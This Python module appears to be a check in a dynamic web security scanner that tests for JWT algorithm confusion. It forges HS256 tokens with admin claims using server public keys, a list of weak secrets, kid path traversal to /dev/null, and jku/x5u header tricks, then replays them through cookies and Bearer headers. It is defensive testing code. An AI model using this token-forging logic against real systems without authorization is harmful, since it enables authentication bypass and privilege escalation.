"""JWT algorithm-confusion (RS256 -> HS256) check.

Page-scoped. Locates a JWT on the current page, tries to obtain the
server's public key from a JWKS endpoint or a literal PEM, forges
HS256 tokens with that key (or common weak secrets / kid-jku-x5u
tricks), and replays them via cookie substitution and Bearer header.
A finding is raised only when new privilege markers appear that are
absent from the baseline and are not a reflection of the token.
``jwt`` and ``cryptography`` are optional; stdlib fallbacks apply.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
import secrets as _secrets
from typing import List, Optional, Tuple
from urllib.parse import urlparse

from playwright.async_api import BrowserContext, Page

from core.enums import EvidenceType, FindingSource
from core.models import Finding

from dast.injectors.vuln_types import get as get_vuln_type

from .base_check import BaseCheck

logger = logging.getLogger(__name__)

# Optional dependencies -- never hard requirements.
try:
    import jwt as _pyjwt
except Exception:  # pragma: no cover - environment dependent
    _pyjwt = None

try:
    from cryptography.hazmat.primitives import serialization as _serial
    from cryptography.hazmat.primitives.asymmetric import rsa as _rsa
except Exception:  # pragma: no cover - environment dependent
    _serial = None
    _rsa = None


_JWT_RE = re.compile(
    r"eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*"
)

_TIMEOUT_MS = 8000
_MAX_REPLAYS = 12

_JWKS_PATHS = (
    "/.well-known/jwks.json",
    "/jwks.json",
    "/jwks",
    "/.well-known/jwks",
)

_WEAK_SECRETS = (
    "secret", "changeme", "password", "jwt-secret", "jwt_secret",
    "your-secret-key", "123456", "admin", "test", "supersecret",
    "secretkey", "letmein",
)

_PRIVILEGE_MARKERS = ("admin", "is_admin", "role", "dashboard")


def _b64url_decode_bytes(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _reflects_payload(payload: str, response: str) -> bool:
    """True when the response merely echoes the token (an FP guard)."""
    if not payload or not response:
        return False
    if payload in response:
        return True
    try:
        from html import escape
        from urllib.parse import quote, unquote

        decoded = unquote(payload)
        if decoded and decoded != payload and decoded in response:
            return True
        encoded = quote(payload, safe="")
        if encoded and encoded != payload and encoded in response:
            return True
        escaped = escape(payload, quote=False)
        if escaped and escaped != payload and escaped in response:
            return True
    except Exception:
        pass
    return False


def _jwk_to_pem(jwk: dict) -> Optional[bytes]:
    """Convert an RSA JWK (n/e) into a PEM SubjectPublicKeyInfo blob."""
    if _rsa is None or _serial is None:
        logger.debug("JWT alg confusion: cryptography unavailable for JWK")
        return None
    try:
        n = _b64url_decode_bytes(jwk["n"])
        e = _b64url_decode_bytes(jwk["e"])
        numbers = _rsa.RSAPublicNumbers(
            int.from_bytes(e, "big"), int.from_bytes(n, "big")
        )
        return numbers.public_key().public_bytes(
            _serial.Encoding.PEM,
            _serial.PublicFormat.SubjectPublicKeyInfo,
        )
    except Exception as exc:
        logger.debug("JWT alg confusion: JWK n/e -> PEM failed: %s", exc)
        return None


def _forge_hs256(
    payload: dict, header: dict, secret: bytes,
) -> Optional[str]:
    """Produce a 3-part HS256 JWT; PyJWT preferred, stdlib fallback."""
    if _pyjwt is not None:
        try:
            return _pyjwt.encode(
                payload, secret, algorithm="HS256", headers=header,
            )
        except Exception as exc:
            logger.debug(
                "JWT alg confusion: PyJWT encode failed (%s); "
                "falling back to stdlib", exc,
            )
    try:
        h = _b64url_encode(
            json.dumps(header, separators=(",", ":")).encode()
        )
        p = _b64url_encode(
            json.dumps(payload, separators=(",", ":")).encode()
        )
        signing_input = f"{h}.{p}".encode("ascii")
        sig = hmac.new(secret, signing_input, hashlib.sha256).digest()
        return f"{h}.{p}.{_b64url_encode(sig)}"
    except Exception as exc:
        logger.debug("JWT alg confusion: stdlib HS256 forge failed: %s", exc)
        return None


class JwtAlgConfusionCheck(BaseCheck):
    """RS256 -> HS256 confusion plus kid/jku/x5u manipulation."""

    name = "jwt-alg-confusion"

    def __init__(self, config, confirmer=None):
        super().__init__(config)
        self.confirmer = confirmer
        self._tested_hosts: set = set()

    async def run(
        self, page: Page, context: BrowserContext,
        url: str, target_host: str,
    ) -> List[Finding]:
        out: List[Finding] = []
        # JWKS endpoints and token replay behaviour are host-level; one
        # probe per host is sufficient and keeps the page loop cheap.
        if target_host in self._tested_hosts:
            return out
        self._tested_hosts.add(target_host)

        token, _location, cookie_name = await self._locate_token(
            page, context, url,
        )
        if not token:
            return out

        header = self._original_header(token)
        payload = self._elevated_payload(token)
        cookies = await self._cookies(context, url) if cookie_name else []
        baseline = await self._fetch_baseline(context, url)

        public_keys = await self._fetch_public_keys(context, url)

        candidates: List[Tuple[str, str]] = []
        for label, pem in public_keys:
            forged = _forge_hs256(payload, header, pem)
            if forged:
                candidates.append((label, forged))

        secrets_to_try = list(_WEAK_SECRETS)
        host = urlparse(url).hostname or (target_host or "")
        if host:
            secrets_to_try.insert(0, host)
        for secret in secrets_to_try:
            forged = _forge_hs256(payload, header, secret.encode())
            if forged:
                candidates.append(
                    (f"weak HS256 secret {secret!r}", forged)
                )

        # Only reach for key-source manipulation when no usable key was
        # recovered from the JWKS endpoints.
        if not public_keys:
            candidates.extend(self._header_attack_candidates(payload, header))

        replays = 0
        for label, forged in candidates:
            if replays >= _MAX_REPLAYS:
                break

            if cookies:
                replays += 1
                body = await self._replay_cookie(
                    context, url, cookies, token, forged,
                )
                markers = self._privilege_markers(forged, body, baseline)
                if markers:
                    return [self._make_finding(
                        url, forged, label, "cookie substitution",
                        markers, body, baseline,
                    )]
                if replays >= _MAX_REPLAYS:
                    break

            replays += 1
            body = await self._replay_bearer(context, url, forged)
            markers = self._privilege_markers(forged, body, baseline)
            if markers:
                return [self._make_finding(
                    url, forged, label, "Authorization: Bearer",
                    markers, body, baseline,
                )]

        return out

    # ------------------------------------------------------------------
    # Token discovery / crafting
    # ------------------------------------------------------------------
    @staticmethod
    async def _locate_token(
        page: Page, context: BrowserContext, url: str,
    ) -> Tuple[Optional[str], str, Optional[str]]:
        """Return (token, location, cookie_name) mirroring JwtCheck."""
        try:
            cookies = await context.cookies(url)
            for c in cookies:
                if _JWT_RE.match(c.get("value", "")):
                    return c["value"], "cookie", c.get("name")
        except Exception as exc:
            logger.debug("JWT alg confusion: cookie scan failed: %s", exc)

        try:
            html = await page.content()
            match = _JWT_RE.search(html)
            if match:
                return match.group(0), "header", None
        except Exception as exc:
            logger.debug("JWT alg confusion: HTML scan failed: %s", exc)

        try:
            ls_token = await page.evaluate(
                """() => {
                    for (const k of Object.keys(localStorage)) {
                        const v = localStorage.getItem(k) || '';
                        if (v.startsWith('eyJ') && v.split('.').length === 3)
                            return v;
                    }
                    return null;
                }"""
            )
            if ls_token:
                return ls_token, "header", None
        except Exception as exc:
            logger.debug(
                "JWT alg confusion: localStorage scan failed: %s", exc,
            )

        return None, "", None

    @staticmethod
    def _decode_part(token: str, index: int) -> Optional[dict]:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        try:
            decoded = _b64url_decode_bytes(parts[index]).decode("utf-8")
            value = json.loads(decoded)
            return value if isinstance(value, dict) else None
        except Exception:
            return None

    @classmethod
    def _original_header(cls, token: str) -> dict:
        header = dict(cls._decode_part(token, 0) or {"typ": "JWT"})
        header["alg"] = "HS256"
        header.pop("crit", None)
        return header

    @classmethod
    def _elevated_payload(cls, token: str) -> dict:
        payload = dict(cls._decode_part(token, 1) or {})
        payload["role"] = "admin"
        payload["is_admin"] = True
        payload["admin"] = True
        payload["scope"] = "admin"
        return payload

    def _header_attack_candidates(
        self, payload: dict, header: dict,
    ) -> List[Tuple[str, str]]:
        """kid traversal / jku / x5u tokens when no key is available."""
        candidates: List[Tuple[str, str]] = []

        kid_header = dict(header)
        kid_header["kid"] = "../../../../dev/null"
        token = _forge_hs256(payload, kid_header, b"")
        if token:
            candidates.append((
                "kid traversal (../../../../dev/null, empty HMAC secret)",
                token,
            ))

        marker = _secrets.token_hex(6)
        for field in ("jku", "x5u"):
            extra = dict(header)
            extra.pop("kid", None)
            extra[field] = f"https://{marker}.example.com/jwks.json"
            token = _forge_hs256(payload, extra, b"")
            if token:
                candidates.append((
                    f"{field} -> {marker}.example.com/jwks.json", token,
                ))
        return candidates

    # ------------------------------------------------------------------
    # Public-key retrieval
    # ------------------------------------------------------------------
    async def _fetch_public_keys(
        self, context: BrowserContext, url: str,
    ) -> List[Tuple[str, bytes]]:
        """Try common JWKS paths; return (label, PEM bytes) pairs."""
        keys: List[Tuple[str, bytes]] = []
        parsed = urlparse(url)
        origin = f"{parsed.scheme}://{parsed.netloc}"

        for path in _JWKS_PATHS:
            try:
                resp = await context.request.get(
                    origin + path, timeout=_TIMEOUT_MS,
                )
                text = await resp.text()
            except Exception as exc:
                logger.debug(
                    "JWT alg confusion: JWKS fetch %s failed: %s", path, exc,
                )
                continue
            if not text:
                continue

            # Literal PEM served directly by the endpoint.
            if "-----BEGIN" in text and not text.lstrip().startswith("{"):
                keys.append((f"literal PEM at {path}", text.strip().encode()))
                continue

            try:
                data = json.loads(text)
            except Exception:
                continue

            if isinstance(data, str) and "-----BEGIN" in data:
                keys.append((f"literal PEM at {path}", data.strip().encode()))
                continue
            if not isinstance(data, dict):
                continue

            for jwk in data.get("keys", []):
                if not isinstance(jwk, dict):
                    continue
                if jwk.get("kty") not in (None, "RSA"):
                    continue
                if "n" not in jwk or "e" not in jwk:
                    continue
                pem = _jwk_to_pem(jwk)
                if pem:
                    label = f"JWKS n/e public key at {path}"
                    if jwk.get("kid"):
                        label += f" (kid={jwk['kid']})"
                    keys.append((label, pem))
                    break  # one key per endpoint is enough

        if not keys:
            logger.debug(
                "JWT alg confusion: no usable signing key from JWKS endpoints",
            )
        return keys

    # ------------------------------------------------------------------
    # Replay + confirmation (all exceptions swallowed at debug level)
    # ------------------------------------------------------------------
    @staticmethod
    async def _cookies(context: BrowserContext, url: str) -> List[dict]:
        try:
            return list(await context.cookies(url))
        except Exception as exc:
            logger.debug("JWT alg confusion: cookie snapshot failed: %s", exc)
            return []

    @staticmethod
    async def _fetch_baseline(context: BrowserContext, url: str) -> str:
        try:
            resp = await context.request.get(url, timeout=_TIMEOUT_MS)
            return await resp.text()
        except Exception as exc:
            logger.debug("JWT alg confusion: baseline fetch failed: %s", exc)
            return ""

    @staticmethod
    async def _replay_cookie(
        context: BrowserContext, url: str, cookies: List[dict],
        token: str, forged: str,
    ) -> str:
        """Swap the JWT cookie, replay, and ALWAYS restore originals."""
        modified = [dict(c) for c in cookies]
        changed = False
        for c in modified:
            if c.get("value") == token:
                c["value"] = forged
                changed = True
        if not changed:
            return ""
        try:
            await context.add_cookies(modified)
            resp = await context.request.get(url, timeout=_TIMEOUT_MS)
            return await resp.text()
        except Exception as exc:
            logger.debug("JWT alg confusion: cookie replay failed: %s", exc)
            return ""
        finally:
            # This is the restoration the stock JwtCheck omits.
            try:
                await context.add_cookies(cookies)
            except Exception as exc:
                logger.debug(
                    "JWT alg confusion: cookie restore failed: %s", exc,
                )

    @staticmethod
    async def _replay_bearer(
        context: BrowserContext, url: str, forged: str,
    ) -> str:
        """Per-request Bearer header; no persistent header state to leak."""
        headers = {"Authorization": f"Bearer {forged}"}
        try:
            resp = await context.request.get(
                url, headers=headers, timeout=_TIMEOUT_MS,
            )
            return await resp.text()
        except Exception as exc:
            logger.debug("JWT alg confusion: Bearer replay failed: %s", exc)
            return ""
        finally:
            headers = None  # explicit cleanup of the temporary header

    @staticmethod
    def _privilege_markers(
        forged: str, body: str, baseline: str,
    ) -> List[str]:
        if not body or _reflects_payload(forged, body):
            return []
        lowered = body.lower()
        base_lower = baseline.lower()
        return [
            marker for marker in _PRIVILEGE_MARKERS
            if marker in lowered and marker not in base_lower
        ]

    def _make_finding(
        self, url: str, forged: str, label: str, channel: str,
        markers: List[str], body: str, baseline: str,
    ) -> Finding:
        evidence = (
            f"Forged HS256 JWT accepted via {channel}. "
            f"Signing material: {label}. "
            f"New privilege markers: {', '.join(markers)}."
        )
        if self.confirmer is not None:
            try:
                result = self.confirmer.confirm(
                    "jwt_alg_confusion", forged, body, baseline, 0, 0,
                )
                if getattr(result, "confirmed", False) and result.evidence:
                    evidence += f" Confirmer: {result.evidence}"
            except Exception as exc:
                logger.debug("JWT alg confusion: confirmer error: %s", exc)

        vt = get_vuln_type("jwt_alg_confusion")
        return Finding(
            source=FindingSource.DAST.value,
            rule_id="DAST:JWT_ALG_CONFUSION-CONFIRMED",
            category=vt.label,
            url=url,
            severity=vt.default_severity,
            confidence="HIGH",
            confidence_score=90,
            cwe=[vt.cwe],
            owasp=[vt.owasp],
            description=evidence,
            evidence=evidence,
            evidence_type=EvidenceType.STATIC.value,
            payload=forged,
            mitigation=vt.default_mitigation,
            verdict="TRUE_POSITIVE",
            affected_urls=[url],
            poc_screenshot=None,
        )
